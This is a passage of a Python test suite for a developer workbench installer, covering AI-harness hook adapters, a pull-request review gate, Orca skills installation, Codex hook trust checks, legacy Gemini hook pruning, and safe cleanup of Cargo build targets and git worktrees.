    assert json.loads((cfg_dir / "config.json").read_text(encoding="utf-8"))["harnesses"] == ["claude", "codex"]

    # Overwriting hooks.json with an unrelated user hook must make `install.sh check` fail codex-config
    (tmp_path / ".codex" / "hooks.json").write_text(json.dumps({"hooks": {"Stop": []}}), encoding="utf-8")
    rc_bad = subprocess.run([str(REPO / "install.sh"), "check"], env=env, capture_output=True, text=True)
    assert rc_bad.returncode == 1
    assert "[FAIL] codex-config" in rc_bad.stdout


def test_antigravity_hook_adapter_outputs(tmp_path: Path):
    sys.path.insert(0, str(REPO / "lib"))
    import wbhook
    from adapters import antigravity as agy

    pre = {
        "hookEventName": "PreToolUse", "conversationId": "conv-1",
        "toolCall": {"id": "t1", "name": "run_command", "args": {"CommandLine": "gh pr create", "IsDaemon": True}},
    }
    ev = agy.hook_event(pre, "pre_tool", {})
    assert ev["event"] == "pre_tool" and ev["tool"] == "shell" and ev["command"] == "gh pr create"
    assert ev["session_id"] == "conv-1" and ev["background"] is True

    # Deny and ask are JSON decisions on exit 0 (Antigravity fails open on non-zero exits)
    out, err, code = agy.hook_output(ev, {"decision": "deny", "reason": "no review"})
    assert code == 0 and json.loads(out) == {"decision": "deny", "reason": "no review"}
    out, _, code = agy.hook_output(ev, {"decision": "ask", "reason": "sure?"})
    assert code == 0 and json.loads(out)["decision"] == "ask"

    # Prompt context goes in as an injected system message
    pev = agy.hook_event({"hookEventName": "PreInvocation", "lastUserInput": "hi"}, "prompt", {})
    assert pev["event"] == "prompt" and pev["prompt"] == "hi"
    out, _, _ = agy.hook_output(pev, {"decision": "context", "context": "remember X"})
    assert json.loads(out) == {"injectSteps": [{"systemMessage": {"systemMessage": "remember X"}}]}

    # Stop block keeps the loop running via decision=continue
    sev = agy.hook_event({"hookEventName": "Stop", "continuationActive": True}, "stop", {})
    assert sev["stop_active"] is True
    out, _, _ = agy.hook_output(sev, {"decision": "block", "reason": "log first"})
    assert json.loads(out) == {"decision": "continue", "reason": "log first"}

    # A crashing fail-closed hook still denies on exit 0 under antigravity, and exits 2 elsewhere
    def boom(_event):
        raise RuntimeError("kaput")
    out, err, code = wbhook.respond("antigravity", boom, "pre_tool", json.dumps(pre), {}, fail_open=False)
    assert code == 0 and json.loads(out)["decision"] == "deny" and "kaput" in json.loads(out)["reason"]
    out, err, code = wbhook.respond("codex", boom, "pre_tool", json.dumps({"tool_name": "Bash"}), {}, fail_open=False)
    assert code == 2 and "kaput" in err

    # add_hook writes the documented shapes: matcher groups for tool events, flat handler lists otherwise
    doc = {}
    agy.add_hook(doc, "a", "PreToolUse", "run_command", "x")
    agy.add_hook(doc, "b", "Stop", "", "y")
    assert doc == {
        "a": {"PreToolUse": [{"hooks": [{"type": "command", "command": "x"}], "matcher": "run_command"}]},
        "b": {"Stop": [{"type": "command", "command": "y"}]},
    }
    agy.remove_hook(doc, "a")
    assert list(doc) == ["b"]


def test_review_gate_sh_fallback_denies_as_json_for_antigravity(tmp_path: Path):
    # No python3 on PATH: the shell fallback must still refuse gh pr create, as JSON + exit 0 for Antigravity
    bin_dir = tmp_path / "bin"
    bin_dir.mkdir()
    for tool in ("sh", "cat", "dirname", "grep", "printf"):
        found = subprocess.run(["sh", "-c", f"command -v {tool}"], capture_output=True, text=True).stdout.strip()
        if found.startswith("/"):
            (bin_dir / tool).symlink_to(found)
    payload = json.dumps({"hookEventName": "PreToolUse", "toolCall": {"name": "run_command", "args": {"CommandLine": "gh pr create"}}})
    env = {"PATH": str(bin_dir), "WB_HOOK_ADAPTER": "antigravity"}
    r = subprocess.run(["/bin/sh", str(REPO / "hooks" / "review-gate.sh")], input=payload, env=env, capture_output=True, text=True)
    assert r.returncode == 0, r.stderr
    assert json.loads(r.stdout)["decision"] == "deny"
    r2 = subprocess.run(["/bin/sh", str(REPO / "hooks" / "review-gate.sh")], input=payload, env={"PATH": str(bin_dir)}, capture_output=True, text=True)
    assert r2.returncode == 2 and r2.stdout == ""


def test_orca_install_finds_deb_orca_ide_shim():
    text = (REPO / "bin" / "orca-install-ubuntu").read_text(encoding="utf-8")
    # The 1.4.x .deb ships its CLI shim at /opt/Orca/resources/bin/orca-ide and links /usr/bin/orca-ide to it
    import re
    m = re.search(r"grep -E '([^']+)' \| grep -v '\^/usr/bin/orca\$'", text)
    assert m, "dpkg -L candidate filter not found"
    rx = re.compile(m.group(1))
    assert rx.search("/opt/Orca/resources/bin/orca-ide")
    assert not rx.search("/opt/Orca/resources/bin/orca-terminal-host")
    assert "/usr/bin/orca-ide" in text
    assert "skills install --skill orca-cli --skill orchestration" in text


def test_install_configures_orca_skills_and_checks_post_install_config(tmp_path: Path):
    env = _env(tmp_path)
    fake_bin = tmp_path / "fakebin"
    fake_bin.mkdir()
    orca_log = tmp_path / "orca-args.json"
    orca_bin = fake_bin / "orca"
    # Present an excluded harness CLI on PATH to confirm install.sh honors configured harnesses only
    _stub(fake_bin / "claude", "#!/bin/sh\nexit 0\n")
    _stub(
        orca_bin,
        NL.join([
            "#!/usr/bin/env python3",
            "import json, os, sys",
            "from pathlib import Path",
            "args = sys.argv[1:]",
            "if args == ['--help']:",
            "    print('worktree list')",
            "    sys.exit(0)",
            "if args == ['--version']:",
            "    print('1.4.999')",
            "    sys.exit(0)",
            "if args[:3] == ['worktree', 'list', '--json']:",
            "    print(json.dumps({'result': {'worktrees': []}}))",
            "    sys.exit(0)",
            "if args[:2] == ['skills', 'install']:",
            "    fail_mode = os.environ.get('ORCA_SKILLS_FAIL')",
            "    if fail_mode == 'whitespace':",
            "        print('   \\n  ', file=sys.stderr)",
            "        sys.exit(1)",
            "    if fail_mode:",
            "        print('simulated skill error', file=sys.stderr)",
            "        sys.exit(1)",
            "    log = os.environ.get('ORCA_STUB_LOG')",
            "    if log:",
            "        Path(log).write_text(json.dumps(args), encoding='utf-8')",
            "    home = Path(os.environ['HOME'])",
            "    skills = [args[i + 1] for i in range(len(args) - 1) if args[i] == '--skill']",
            "    agents = set(args[args.index('--agent') + 1].split(',')) if '--agent' in args else {'codex', 'antigravity', 'claude'}",
            "    roots = [home / '.agents' / 'skills']",
            "    if 'antigravity' in agents:",
            "        roots.append(home / '.gemini' / 'config' / 'skills')",
            "    if 'claude' in agents:",
            "        roots.append(home / '.claude' / 'skills')",
            "    ver = os.environ.get('ORCA_SKILL_VER', 'v2')",
            "    for sk in skills:",
            "        for root in roots:",
            "            d = root / sk",
            "            d.mkdir(parents=True, exist_ok=True)",
            "            (d / 'SKILL.md').write_text(f'---\\nname: {sk}\\nversion: {ver}\\n---\\n', encoding='utf-8')",
            "    sys.exit(0)",
            "sys.exit(0)",
            "",
        ]),
    )
    (fake_bin / "orca-ide").symlink_to(orca_bin)
    env["PATH"] = f"{fake_bin}:{env['PATH']}"
    env["ORCA_STUB_LOG"] = str(orca_log)

    # Seed an outdated skill in both a configured target and an excluded claude target
    for old_root in (tmp_path / ".agents" / "skills", tmp_path / ".claude" / "skills"):
        old_dir = old_root / "orchestration"
        old_dir.mkdir(parents=True, exist_ok=True)
        (old_dir / "SKILL.md").write_text("---\nname: orchestration\nversion: old\n---\n", encoding="utf-8")

    # --dry-run reports planned Orca skills install without executing it
    r_dry = subprocess.run([str(REPO / "install.sh"), "--dry-run"], env=env, capture_output=True, text=True)
    assert r_dry.returncode == 0, r_dry.stdout + r_dry.stderr
    assert "skills install" in r_dry.stdout
    assert not orca_log.exists()
    assert "version: old" in (tmp_path / ".agents" / "skills" / "orchestration" / "SKILL.md").read_text(encoding="utf-8")

    # Real install invokes orca skills install scoped to configured harnesses only (antigravity,codex),
    # updates outdated selected destinations, and leaves excluded claude untouched.
    r = subprocess.run([str(REPO / "install.sh")], env=env, capture_output=True, text=True)
    assert r.returncode == 0, r.stdout + r.stderr
    recorded = json.loads(orca_log.read_text(encoding="utf-8"))
    assert recorded[:2] == ["skills", "install"]
    assert "orca-cli" in recorded and "orchestration" in recorded
    assert "--agent" in recorded
    agents_arg = recorded[recorded.index("--agent") + 1].split(",")
    assert agents_arg == ["antigravity", "codex"], agents_arg
    assert "version: v2" in (tmp_path / ".agents" / "skills" / "orchestration" / "SKILL.md").read_text(encoding="utf-8")
    assert "version: v2" in (tmp_path / ".gemini" / "config" / "skills" / "orchestration" / "SKILL.md").read_text(encoding="utf-8")
    assert "version: old" in (tmp_path / ".claude" / "skills" / "orchestration" / "SKILL.md").read_text(encoding="utf-8")

    # install.sh check and wb-status surface orca-skills, git-identity, and codex-hooks-trust warnings
    rc = subprocess.run([str(REPO / "install.sh"), "check"], env=env, capture_output=True, text=True)
    assert rc.returncode == 0, rc.stdout + rc.stderr
    assert "[OK  ] orca-skills" in rc.stdout, rc.stdout
    assert "[WARN] git-identity" in rc.stdout, rc.stdout
    assert "[WARN] codex-hooks-trust" in rc.stdout and "0/6" in rc.stdout, rc.stdout

    ws = subprocess.run([str(tmp_path / ".local" / "bin" / "wb-status")], env=env, capture_output=True, text=True)
    assert ws.returncode == 0, ws.stderr
    assert "orca     : 1.4.999" in ws.stdout and "skills: orca-cli, orchestration" in ws.stdout, ws.stdout
    assert "git-identity:MISSING" in ws.stdout and "codex-hooks:0/6 trust entries" in ws.stdout, ws.stdout

    # Removing an Antigravity-linked Orca skill triggers warnings in check and wb-status
    (tmp_path / ".gemini" / "config" / "skills" / "orchestration" / "SKILL.md").unlink()
    rc_miss = subprocess.run([str(REPO / "install.sh"), "check"], env=env, capture_output=True, text=True)
    assert rc_miss.returncode == 0
    assert "[WARN] orca-skills" in rc_miss.stdout and "orchestration" in rc_miss.stdout and "--agent antigravity,codex" in rc_miss.stdout, rc_miss.stdout
    ws_miss = subprocess.run([str(tmp_path / ".local" / "bin" / "wb-status")], env=env, capture_output=True, text=True)
    assert "skills missing: orchestration" in ws_miss.stdout, ws_miss.stdout

    # Unrelated or partial Codex hook trust entries must NOT pass as trusted (no false positive)
    codex_hooks = tmp_path / ".codex" / "hooks.json"
    (tmp_path / ".codex" / "config.toml").write_text(
        NL.join([
            f'[hooks.state."{codex_hooks}:session_start:0:0"]',
            'trusted_hash = "sha256:unrelated"',
            f'[hooks.state."{codex_hooks}:pre_tool_use:0:0"]',
            'trusted_hash = "sha256:partial"',
            "",
        ]),
        encoding="utf-8",
    )
    rc_part = subprocess.run([str(REPO / "install.sh"), "check"], env=env, capture_output=True, text=True)
    assert "[WARN] codex-hooks-trust" in rc_part.stdout and "1/6" in rc_part.stdout, rc_part.stdout

    # Setting git identity and trust entries for all 6 workbench hook slots clears warnings in both tools
    subprocess.run(["git", "config", "--global", "user.name", "Test User"], env=env, check=True)
    subprocess.run(["git", "config", "--global", "user.email", "test@example.com"], env=env, check=True)
    slots = [
        "user_prompt_submit:0:0",
        "pre_tool_use:0:0",
        "pre_tool_use:1:0",
        "pre_tool_use:2:0",
        "pre_tool_use:3:0",
        "stop:0:0",
    ]
    (tmp_path / ".codex" / "config.toml").write_text(
        NL.join(f'[hooks.state."{codex_hooks}:{sl}"]{NL}trusted_hash = "sha256:ok"' for sl in slots) + NL,
        encoding="utf-8",
    )
    rc_ok = subprocess.run([str(REPO / "install.sh"), "check"], env=env, capture_output=True, text=True)
    assert rc_ok.returncode == 0, rc_ok.stdout + rc_ok.stderr
    assert "[OK  ] git-identity" in rc_ok.stdout, rc_ok.stdout
    assert "[OK  ] codex-hooks-trust" in rc_ok.stdout and "6/6" in rc_ok.stdout, rc_ok.stdout
    ws_ok = subprocess.run([str(tmp_path / ".local" / "bin" / "wb-status")], env=env, capture_output=True, text=True)
    assert "git-identity:ok" in ws_ok.stdout and "codex-hooks:6/6 trust entries" in ws_ok.stdout, ws_ok.stdout

    # Explicitly disabling one workbench hook in config.toml drops trust back to 5/6 (WARN)
    (tmp_path / ".codex" / "config.toml").write_text(
        NL.join(
            f'[hooks.state."{codex_hooks}:{sl}"]{NL}trusted_hash = "sha256:ok"'
            + (f"{NL}enabled = false" if sl == "stop:0:0" else "")
            for sl in slots
        ) + NL,
        encoding="utf-8",
    )
    rc_dis = subprocess.run([str(REPO / "install.sh"), "check"], env=env, capture_output=True, text=True)
    assert "[WARN] codex-hooks-trust" in rc_dis.stdout and "5/6" in rc_dis.stdout, rc_dis.stdout

    # Fallback TOML parser handles inline comments conservatively (Python 3.9-3.10 path)
    sys.path.insert(0, str(REPO / "lib"))
    import wbconf as wbconf_mod
    parsed = wbconf_mod._parse_codex_hook_states_fallback(
        NL.join([
            '[hooks.state."/x/hooks.json:stop:0:0"] # header comment',
            'trusted_hash = "sha256:ok" # hash comment',
            "enabled = false # temporarily disabled",
            '[hooks.state."/x/hooks.json:pre_tool_use:0:0"]',
            'trusted_hash = "" # empty hash must stay empty',
            "enabled = true # ok",
            "",
        ])
    )
    assert parsed["/x/hooks.json:stop:0:0"] == {"trusted_hash": "sha256:ok", "enabled": False}
    assert parsed["/x/hooks.json:pre_tool_use:0:0"] == {"trusted_hash": "", "enabled": True}

    # A failing `orca skills install` (including whitespace-only stderr) warns cleanly with scoped retry command
    for mode in ("error", "whitespace"):
        r_fail = subprocess.run(
            [str(REPO / "install.sh")],
            env=dict(env, ORCA_SKILLS_FAIL=mode),
            capture_output=True, text=True,
        )
        assert r_fail.returncode == 0, r_fail.stdout + r_fail.stderr
        assert "WARN:" in r_fail.stderr and "--agent antigravity,codex" in r_fail.stderr, r_fail.stderr


def test_legacy_gemini_hooks_pruned_and_agents_md_updated(tmp_path: Path):
    agents_md = (REPO / "AGENTS.md").read_text(encoding="utf-8")
    for stale in ("Sonnet", "Haiku", "Claude Code's"):
        assert stale not in agents_md, f"stale wording {stale!r} still in AGENTS.md"
    tokenmax_sec = agents_md.split("## Cross-family review rounds", 1)[0]
    assert "Opus" not in tokenmax_sec, "stale Opus subagent wording in Tokenmaxxing section"
    assert "claude-opus-5-5-high" in agents_md

    env = _env(tmp_path)
    hooks_dir = tmp_path / ".local" / "share" / "factorio-workbench" / "hooks"
    gemini_settings = tmp_path / ".gemini" / "settings.json"
    gemini_settings.parent.mkdir(parents=True)
    seed = {
        "hooks": {
            "BeforeAgent": [
                {"hooks": [{"type": "command", "command": f"WB_HOOK_ADAPTER=gemini {hooks_dir / 'memory-inject.py'}"}]},
                {"hooks": [{"type": "command", "command": "/bin/sh /home/user/.orca/agent-hooks/gemini-hook.sh"}]},
            ],
            "BeforeTool": [
                {
                    "matcher": "run_shell_command",
                    "hooks": [
                        {"type": "command", "command": f"WB_HOOK_ADAPTER=gemini {hooks_dir / 'wait-guard.sh'}"},
                        {"type": "command", "command": "echo keep-shared-group-user-hook"},
                    ],
                },
                {"matcher": "run_shell_command", "hooks": [{"type": "command", "command": f"WB_HOOK_ADAPTER=gemini {hooks_dir / 'review-gate.py'}"}]},
            ],
            "AfterAgent": [
                {"hooks": [{"type": "command", "command": str(hooks_dir / "daily-log-stop.sh")}]},
                {"hooks": [{"type": "command", "command": "/bin/sh /home/user/.orca/agent-hooks/gemini-hook.sh"}]},
            ],
        },
        "security": {"auth": {"selectedType": "oauth-personal"}},
    }
    gemini_settings.write_text(json.dumps(seed, indent=2) + NL, encoding="utf-8")

    # --dry-run reports pruning without modifying settings.json byte-for-byte
    before_dry = gemini_settings.read_bytes()
    r_dry = subprocess.run([str(REPO / "install.sh"), "--dry-run"], env=env, capture_output=True, text=True)
    assert r_dry.returncode == 0, r_dry.stdout + r_dry.stderr
    assert f"prune legacy workbench hooks from {gemini_settings}" in r_dry.stdout
    assert gemini_settings.read_bytes() == before_dry

    # Real install (default antigravity,codex) prunes legacy workbench hooks while preserving Orca/user config
    r = subprocess.run([str(REPO / "install.sh")], env=env, capture_output=True, text=True)
    assert r.returncode == 0, r.stdout + r.stderr
    cleaned = json.loads(gemini_settings.read_text(encoding="utf-8"))
    assert cleaned == {
        "hooks": {
            "BeforeAgent": [
                {"hooks": [{"type": "command", "command": "/bin/sh /home/user/.orca/agent-hooks/gemini-hook.sh"}]},
            ],
            "BeforeTool": [
                {
                    "matcher": "run_shell_command",
                    "hooks": [{"type": "command", "command": "echo keep-shared-group-user-hook"}],
                },
            ],
            "AfterAgent": [
                {"hooks": [{"type": "command", "command": "/bin/sh /home/user/.orca/agent-hooks/gemini-hook.sh"}]},
            ],
        },
        "security": {"auth": {"selectedType": "oauth-personal"}},
    }

    # install.sh check is clean when pruned, and warns if stale workbench hooks reappear in settings.json
    rc_ok = subprocess.run([str(REPO / "install.sh"), "check"], env=env, capture_output=True, text=True)
    assert rc_ok.returncode == 0
    assert "legacy-gemini-hooks" not in rc_ok.stdout

    gemini_settings.write_text(json.dumps(seed, indent=2) + NL, encoding="utf-8")
    rc_warn = subprocess.run([str(REPO / "install.sh"), "check"], env=env, capture_output=True, text=True)
    assert rc_warn.returncode == 0
    assert "[WARN] legacy-gemini-hooks" in rc_warn.stdout, rc_warn.stdout

    # Malformed inactive Gemini settings (whole hooks or mixed valid + malformed event) stay untouched byte-for-byte
    for malformed in (
        {"hooks": True, "security": {"ok": 1}},
        {
            "hooks": {
                "BeforeAgent": [
                    {"hooks": [{"type": "command", "command": f"WB_HOOK_ADAPTER=gemini {hooks_dir / 'memory-inject.py'}"}]},
                ],
                "BeforeTool": True,
            },
            "security": {"ok": 2},
        },
    ):
        raw_mal = (json.dumps(malformed, indent=2) + NL).encode("utf-8")
        gemini_settings.write_bytes(raw_mal)
        r_mal = subprocess.run([str(REPO / "install.sh")], env=env, capture_output=True, text=True)
        assert r_mal.returncode == 0, r_mal.stdout + r_mal.stderr
        assert gemini_settings.read_bytes() == raw_mal
        rc_mal = subprocess.run([str(REPO / "install.sh"), "check"], env=env, capture_output=True, text=True)
        assert rc_mal.returncode == 0, rc_mal.stdout + rc_mal.stderr


def test_cargo_config_managed_block_install_check_uninstall(tmp_path: Path):
    sys.path.insert(0, str(REPO / "lib"))
    import wbclean

    # Fresh HOME with ~/.cargo dir -> install creates managed config.toml, uninstall removes it cleanly
    env = _env(tmp_path)
    (tmp_path / ".cargo").mkdir()
    r_dry = subprocess.run([str(REPO / "install.sh"), "--dry-run"], env=env, capture_output=True, text=True)
    assert r_dry.returncode == 0, r_dry.stdout + r_dry.stderr
    assert not (tmp_path / ".cargo" / "config.toml").exists()

    r_inst = subprocess.run([str(REPO / "install.sh")], env=env, capture_output=True, text=True)
    assert r_inst.returncode == 0, r_inst.stdout + r_inst.stderr
    cfg_toml = tmp_path / ".cargo" / "config.toml"
    assert cfg_toml.is_file()
    txt = cfg_toml.read_text(encoding="utf-8")
    assert wbclean.CARGO_BLOCK_BEGIN in txt and 'debug = "line-tables-only"' in txt and "debug = 0" in txt
    ok, detail = wbclean.cargo_config_status(tmp_path)
    assert ok, detail

    rc = subprocess.run([str(REPO / "install.sh"), "check"], env=env, capture_output=True, text=True)
    assert rc.returncode == 0, rc.stdout + rc.stderr
    assert "[OK  ] cargo-debug" in rc.stdout and ("[OK  ] disk" in rc.stdout or "[WARN] disk" in rc.stdout)

    # User custom entries outside our block are preserved on reinstall & uninstall
    cfg_toml.write_text('[net]\noffline = true\n\n' + txt, encoding="utf-8")
    r_un = subprocess.run([str(REPO / "install.sh"), "uninstall"], env=env, capture_output=True, text=True)
    assert r_un.returncode == 0, r_un.stdout + r_un.stderr
    assert cfg_toml.is_file()
    rem = cfg_toml.read_text(encoding="utf-8")
    assert "[net]" in rem and wbclean.CARGO_BLOCK_BEGIN not in rem

    # Regression: debug = true must NOT pass slim check (Python True == 1 trap)
    # and spaced/dotted user [profile . dev] or invalid TOML must NOT be clobbered
    for user_toml, expect_action in (
        ("[profile.dev]\ndebug = true\n", "skipped-user-profile"),
        ("[profile . dev]\ndebug = 2\n", "skipped-user-profile"),
        ("profile.dev.debug = 2\n", "skipped-user-profile"),
        ("[broken toml ===", "skipped-invalid-toml"),
    ):
        cfg_toml.write_text(user_toml, encoding="utf-8")
        action, _ = wbclean.upsert_cargo_config(tmp_path, dry=False)
        assert action == expect_action, (user_toml, action)
        assert cfg_toml.read_text(encoding="utf-8") == user_toml
        ok_bad, _ = wbclean.cargo_config_status(tmp_path)
        assert not ok_bad, f"should reject {user_toml!r}"


def test_wb_clean_cargo_targets_and_lock_safety(tmp_path: Path):
    import fcntl
    import time as _time
    sys.path.insert(0, str(REPO / "lib"))
    import wbclean

    now = _time.time()
    old_ts = now - 5 * 86400.0
    very_old_ts = now - 20 * 86400.0
    fresh_ts = now - 3600.0

    def _set_tree_mtime(root: Path, ts: float) -> None:
        for cur, dirs, files in os.walk(root, topdown=False, followlinks=False):
            for fn in files:
                fp = os.path.join(cur, fn)
                if not os.path.islink(fp):
                    os.utime(fp, (ts, ts))
            for dn in dirs:
                dp = os.path.join(cur, dn)
                if not os.path.islink(dp):
                    os.utime(dp, (ts, ts))
        os.utime(root, (ts, ts))

    # Repo 1: Cargo 1.100+ layout + classic deps + incremental + dead-PID temp dotfile + symlink escape attempt
    repo1 = tmp_path / "code" / "active-game"
    t1 = repo1 / "target"
    (t1 / "CACHEDIR.TAG").parent.mkdir(parents=True)
    (repo1 / "Cargo.toml").write_text("[package]\nname='g'\n", encoding="utf-8")
    (t1 / "CACHEDIR.TAG").write_text(wbclean.CACHEDIR_TAG_PREFIX + "\n", encoding="utf-8")

    h_keep = t1 / "debug" / "build" / "game" / "1111111111111111" / "out"
    h_stale = t1 / "debug" / "build" / "game" / "2222222222222222" / "out"
    h_keep.mkdir(parents=True)
    h_stale.mkdir(parents=True)
    keep_bin = h_keep / "game-1111111111111111"
    keep_bin.write_bytes(b"A" * 4096)
    orphan_dead = h_keep / ".game.99999999"
    orphan_dead.write_bytes(b"B" * 8192)
    orphan_live = h_keep / f".game.{os.getpid()}"
    orphan_live.write_bytes(b"C" * 2048)
    stale_bin = h_stale / "game-2222222222222222"
    stale_bin.write_bytes(b"D" * 16384)

    deps = t1 / "debug" / "deps"
    deps.mkdir(parents=True)
    dep_new = deps / "libfoo-aaaaaaaaaaaaaaaa.rlib"
    dep_old = deps / "libfoo-bbbbbbbbbbbbbbbb.rlib"
    dep_new.write_bytes(b"E" * 1024)
    dep_old.write_bytes(b"F" * 4096)

    inc_new = t1 / "debug" / "incremental" / "game-aaaaaaaaaaaa"
    inc_old = t1 / "debug" / "incremental" / "game-bbbbbbbbbbbb"
    inc_unknown = t1 / "debug" / "incremental" / "custom-notes"
    inc_new.mkdir(parents=True)
    inc_old.mkdir(parents=True)
    inc_unknown.mkdir(parents=True)
    (inc_new / "s.bin").write_bytes(b"G" * 1024)
    (inc_old / "s.bin").write_bytes(b"H" * 4096)
    (inc_unknown / "keep.txt").write_text("keep\n", encoding="utf-8")

    outside_dir = tmp_path / "outside-secret"
    outside_dir.mkdir()
    (outside_dir / "precious.txt").write_text("do not delete\n", encoding="utf-8")
    (t1 / "debug" / "incremental" / "escape-cccccccccccc").symlink_to(outside_dir)

    _set_tree_mtime(t1, fresh_ts)
    _set_tree_mtime(h_stale.parent, old_ts)
    os.utime(orphan_dead, (old_ts, old_ts))
    os.utime(dep_old, (old_ts, old_ts))
    _set_tree_mtime(inc_old, old_ts)
    _set_tree_mtime(inc_unknown, old_ts)
    _set_tree_mtime(outside_dir, old_ts)

    # Repo 2: Completely idle for 20 days with valid CACHEDIR.TAG and BOTH root + nested lockfiles
    repo2 = tmp_path / "code" / "old-proto"
    t2 = repo2 / "target"
    (t2 / "debug").mkdir(parents=True)
    (repo2 / "Cargo.toml").write_text("[package]\nname='old'\n", encoding="utf-8")
    (t2 / "CACHEDIR.TAG").write_text(wbclean.CACHEDIR_TAG_PREFIX + "\n", encoding="utf-8")
    (t2 / ".cargo-lock").write_text("", encoding="utf-8")
    nested_lock = t2 / "debug" / ".cargo-build-lock"
    nested_lock.write_text("", encoding="utf-8")
    nested_lock_ino = nested_lock.lstat().st_ino
    (t2 / "debug" / "oldbin").write_bytes(b"Z" * 32768)
    _set_tree_mtime(t2, very_old_ts)

    # Repo 3: Locked by active cargo build -> must be skipped completely
    repo3 = tmp_path / "code" / "building-now"
    t3 = repo3 / "target"
    (t3 / "debug").mkdir(parents=True)
    (repo3 / "Cargo.toml").write_text("[package]\nname='busy'\n", encoding="utf-8")
    (t3 / "CACHEDIR.TAG").write_text(wbclean.CACHEDIR_TAG_PREFIX + "\n", encoding="utf-8")
    lockf = t3 / ".cargo-lock"
    lockf.write_text("", encoding="utf-8")
    old_busy = t3 / "debug" / "busybin"
    old_busy.write_bytes(b"Y" * 16384)
    _set_tree_mtime(t3, very_old_ts)

    # Repo 4: No CACHEDIR.TAG -> ambiguous non-Cargo target/, must NOT be discovered or touched
    repo4 = tmp_path / "code" / "non-cargo-target"
    t4 = repo4 / "target"
    t4.mkdir(parents=True)
    (repo4 / "Cargo.toml").write_text("[package]\nname='no-tag'\n", encoding="utf-8")
    (t4 / "asset.bin").write_bytes(b"Q" * 8192)
    _set_tree_mtime(t4, very_old_ts)

    targets = wbclean.discover_cargo_targets(tmp_path / "code", tmp_path / "orca" / "workspaces")
    assert {t.resolve() for t in targets} == {t1.resolve(), t2.resolve(), t3.resolve()}

    fd = os.open(str(lockf), os.O_RDWR)
    try:
        fcntl.flock(fd, fcntl.LOCK_EX | fcntl.LOCK_NB)
        dry = wbclean.clean_cargo_targets(targets, artifact_max_age_days=3, target_max_age_days=14, recent_busy_seconds=60, dry_run=True, now=now)
        assert dry["freed_bytes"] >= 8192 + 16384 + 4096 + 4096 + 32768
        assert str(t3) in dry["skipped_busy"]
        assert orphan_dead.exists() and (t2 / "debug").exists()

        res = wbclean.clean_cargo_targets(targets, artifact_max_age_days=3, target_max_age_days=14, recent_busy_seconds=60, dry_run=False, now=now)
        assert not res["errors"], res["errors"]
        assert not orphan_dead.exists()
        assert orphan_live.exists()
        assert keep_bin.exists()
        assert not h_stale.parent.exists()
        assert dep_new.exists() and not dep_old.exists()
        assert inc_new.exists() and not inc_old.exists()
        assert (inc_unknown / "keep.txt").exists()
        assert (outside_dir / "precious.txt").exists()
        assert not (t2 / "debug" / "oldbin").exists() and (t2 / "CACHEDIR.TAG").exists() and (t2 / ".cargo-lock").exists()
        assert nested_lock.exists() and nested_lock.lstat().st_ino == nested_lock_ino
        assert t3.exists() and old_busy.exists()
        assert (t4 / "asset.bin").exists()
    finally:
        fcntl.flock(fd, fcntl.LOCK_UN)
        os.close(fd)


def test_wb_clean_orca_worktrees_and_cli_and_systemd(tmp_path: Path):
    import time as _time
    # Create a real git repo with 5 worktrees: merged+old, merged+recent, dirty, ignored(.env), unmerged
    repo = tmp_path / "code" / "demo"
    repo.mkdir(parents=True)
    fake_tmp = tmp_path / "fake-tmp"
    fake_tmp.mkdir()
    env = _env(
        tmp_path,
        {
            "GIT_AUTHOR_NAME": "T",
            "GIT_AUTHOR_EMAIL": "t@e",
            "GIT_COMMITTER_NAME": "T",
            "GIT_COMMITTER_EMAIL": "t@e",
            "WB_CLEAN_TMP_DIR": str(fake_tmp),
        },
    )
    subprocess.run(["git", "init", "-b", "main", str(repo)], env=env, check=True, capture_output=True)
    (repo / ".gitignore").write_text(".env\ntarget/\n", encoding="utf-8")
    (repo / "a.txt").write_text("base\n", encoding="utf-8")
    subprocess.run(["git", "-C", str(repo), "add", "."], env=env, check=True)
    subprocess.run(["git", "-C", str(repo), "commit", "-m", "init"], env=env, check=True, capture_output=True)

    ws_root = tmp_path / "orca" / "workspaces" / "demo"
    ws_root.mkdir(parents=True)
    wt_old = ws_root / "merged-old"
    wt_recent = ws_root / "merged-recent"
    wt_dirty = ws_root / "merged-dirty"
    wt_env = ws_root / "merged-has-env"
    wt_unmerged = ws_root / "unmerged-work"
    for p, br in (
        (wt_old, "b-old"),
        (wt_recent, "b-recent"),
        (wt_dirty, "b-dirty"),
        (wt_env, "b-env"),
        (wt_unmerged, "b-unmerged"),
    ):
        subprocess.run(["git", "-C", str(repo), "worktree", "add", "-b", br, str(p), "main"], env=env, check=True, capture_output=True)
    # Verified Cargo target/ (with CACHEDIR.TAG) in wt_old is disposable; non-disposable ignored .env in wt_env blocks removal
    (wt_old / "target").mkdir()
    (wt_old / "target" / "CACHEDIR.TAG").write_text("Signature: 8a477f597d28d172789f06886806bc55\n", encoding="utf-8")
    (wt_old / "target" / "a.o").write_bytes(b"X" * 1024)
    (wt_dirty / "untracked.txt").write_text("keep me\n", encoding="utf-8")
    (wt_env / ".env").write_text("SECRET=1\n", encoding="utf-8")
    (wt_unmerged / "feat.txt").write_text("wip\n", encoding="utf-8")
    subprocess.run(["git", "-C", str(wt_unmerged), "add", "."], env=env, check=True)
    subprocess.run(["git", "-C", str(wt_unmerged), "commit", "-m", "wip"], env=env, check=True, capture_output=True)

    now = _time.time()
    old_ts = now - 48 * 3600.0
    rec_ts = now - 1800.0
    os.utime(wt_old, (old_ts, old_ts))
    os.utime(wt_old / "target", (old_ts, old_ts))
    os.utime(wt_old / "target" / "CACHEDIR.TAG", (old_ts, old_ts))
    os.utime(wt_old / "target" / "a.o", (old_ts, old_ts))
    os.utime(wt_recent, (rec_ts, rec_ts))

    rm_log = tmp_path / "orca-rm.log"
    orca_stub = tmp_path / "bin" / "orca"
    wt_payload = [
        {"id": f"r::{wt_old}", "path": str(wt_old), "displayName": "merged-old", "hostId": "local", "isMainWorktree": False, "isPinned": False, "isActive": False, "lastActivityAt": int(old_ts * 1000), "createdAt": int(old_ts * 1000)},
        {"id": f"r::{wt_recent}", "path": str(wt_recent), "displayName": "merged-recent", "hostId": "local", "isMainWorktree": False, "isPinned": False, "isActive": False, "lastActivityAt": int(rec_ts * 1000), "createdAt": int(old_ts * 1000)},
        {"id": f"r::{wt_dirty}", "path": str(wt_dirty), "displayName": "merged-dirty", "hostId": "local", "isMainWorktree": False, "isPinned": False, "isActive": False, "lastActivityAt": int(old_ts * 1000), "createdAt": int(old_ts * 1000)},
